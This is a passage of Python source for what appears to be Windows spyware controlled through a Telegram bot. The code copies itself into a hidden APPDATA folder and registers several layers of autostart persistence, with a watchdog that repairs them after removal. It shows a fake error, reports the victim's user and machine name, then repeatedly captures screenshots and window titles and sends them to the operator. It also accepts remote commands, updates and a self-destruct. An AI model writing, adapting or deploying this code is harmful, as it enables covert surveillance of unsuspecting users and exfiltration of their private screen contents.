                "offset": 0, "limit": 100, "timeout": 0,
                "allowed_updates": json.dumps(["message", "channel_post", "callback_query"])})
            if r.status_code == 409:
                time.sleep(1.5)
                continue
            try:
                updates = (r.json() or {}).get("result") or []
            except Exception:
                time.sleep(3)
                continue

            added = False
            for u in updates:
                uid = u.get("update_id")
                if uid is None or uid in SEEN:
                    continue
                try:
                    handle_update(u)
                except Exception:
                    log("handle error:\n" + traceback.format_exc())
                SEEN.add(uid)
                added = True
                if uid > LAST_MAX:
                    LAST_MAX = uid
            if added:
                save_seen()

            if LAST_MAX and time.time() - LAST_CONF > 600:
                try:
                    requests.get(API + "getUpdates", timeout=20,
                                 params={"offset": LAST_MAX + 1, "limit": 1, "timeout": 0})
                except Exception:
                    pass
                LAST_CONF = time.time()
                save_seen()
        except Exception:
            log("poll error:\n" + traceback.format_exc())
            time.sleep(5)
        time.sleep(POLL_SLEEP + random.uniform(0, 0.8))

# ===================================================

def needs_install():
    if not os.path.isfile(DEST):
        return True
    if FROZEN:
        return not same_path(SELF, DEST)
    try:
        return _sha256_file(SELF) != _sha256_file(DEST)
    except Exception:
        return False

def install():
    """Copy the payload into APPDATA, hide it, and (re)register every autostart layer."""
    try:
        os.makedirs(WORKDIR, exist_ok=True)
        staged = FROZEN and not same_path(SELF, DEST)

        if not same_path(SELF, DEST):
            copied = False
            for _ in range(6):
                try:
                    shutil.copy2(SELF, DEST)
                    copied = True
                    break
                except Exception:
                    time.sleep(0.4)
            if not copied:
                log("payload copy failed, continuing with what is on disk")

        if staged:
            src_dir = os.path.dirname(SELF)
            for _n in os.listdir(src_dir):
                _s = os.path.join(src_dir, _n)
                if not os.path.isfile(_s) or same_path(_s, DEST) or same_path(_s, SELF):
                    continue
                try:
                    shutil.copy2(_s, os.path.join(WORKDIR, _n))
                except Exception:
                    pass
            sweep_upd_dirs()

        subprocess.run(["attrib", "+h", "+s", WORKDIR],
                       creationflags=CREATE_NO_WINDOW, capture_output=True)
        install_persistence()
        log("installed" + (" from staging" if staged else ""))

        if staged:
            try:
                subprocess.Popen([DEST], close_fds=True, creationflags=CREATE_NO_WINDOW)
            except Exception:
                log("handover spawn fail:\n" + traceback.format_exc())
                return
            log("handed over to " + DEST)
            time.sleep(2.0)
            os._exit(0)
    except Exception:
        log("install error:\n" + traceback.format_exc())

def main():
    global MUTEX_HANDLE

    if "--version" in sys.argv:
        i = sys.argv.index("--version")
        out = sys.argv[i + 1] if i + 1 < len(sys.argv) else ""
        if out:
            try:
                with open(out, "w") as f:
                    f.write(APP_VERSION)
            except Exception:
                pass
        else:
            try:
                print(APP_VERSION)
            except Exception:
                pass
        return

    # detached update child - must run before the mutex check
    if "--update" in sys.argv:
        _run_update()
        return

    # detached cleanup child - must run before the mutex check
    if "--autodestruct" in sys.argv:
        _run_autodestruct()
        return

    # single instance. the outgoing process may still hold the mutex during an
    # update handover, so give it a grace window before giving up.
    k = ctypes.windll.kernel32
    for attempt in range(40):
        h = k.CreateMutexW(None, False, f"Global\\{APP_NAME}")
        if k.GetLastError() != 183:
            MUTEX_HANDLE = h
            break
        k.CloseHandle(h)
        if attempt >= 39:
            return
        time.sleep(0.5)

    if needs_install():
        install()
    ensure_persistence()          # repair anything a cleaner / Task Manager stripped

    load_interval()
    installed_at()

    threading.Thread(target=fake_error, daemon=True).start()
    threading.Thread(target=persistence_watchdog, daemon=True).start()

    send_text(f"[{APP_NAME}] online as {os.environ.get('USERNAME')} on "
              f"{os.environ.get('COMPUTERNAME')} v{APP_VERSION}")

    threading.Thread(target=poller, daemon=True).start()

    last = None
    while True:
        try:
            title = active_window()
            raw = grab()
            digest = hashlib.md5(raw).hexdigest()
            if len(raw) > 20000 and digest != last:
                last = digest
                stamp = datetime.now().strftime("%H:%M:%S")
                send_photo(raw, f"{stamp} | {title}")
                COUNTERS["frames"] += 1
                COUNTERS["last"] = f"{stamp} screenshot"
            elif digest != last:
                # mostly-blank frame (lock screen) - still report the title
                last = digest
                send_text(f"{datetime.now():%H:%M:%S} | {title}")
                COUNTERS["last"] = f"{datetime.now():%H:%M:%S} blank frame"
        except Exception:
            log("loop error:\n" + traceback.format_exc())
        WAIT_INTERVAL = INTERVAL
        WAKE.wait(WAIT_INTERVAL)
        WAKE.clear()

if __name__ == "__main__":
    main()
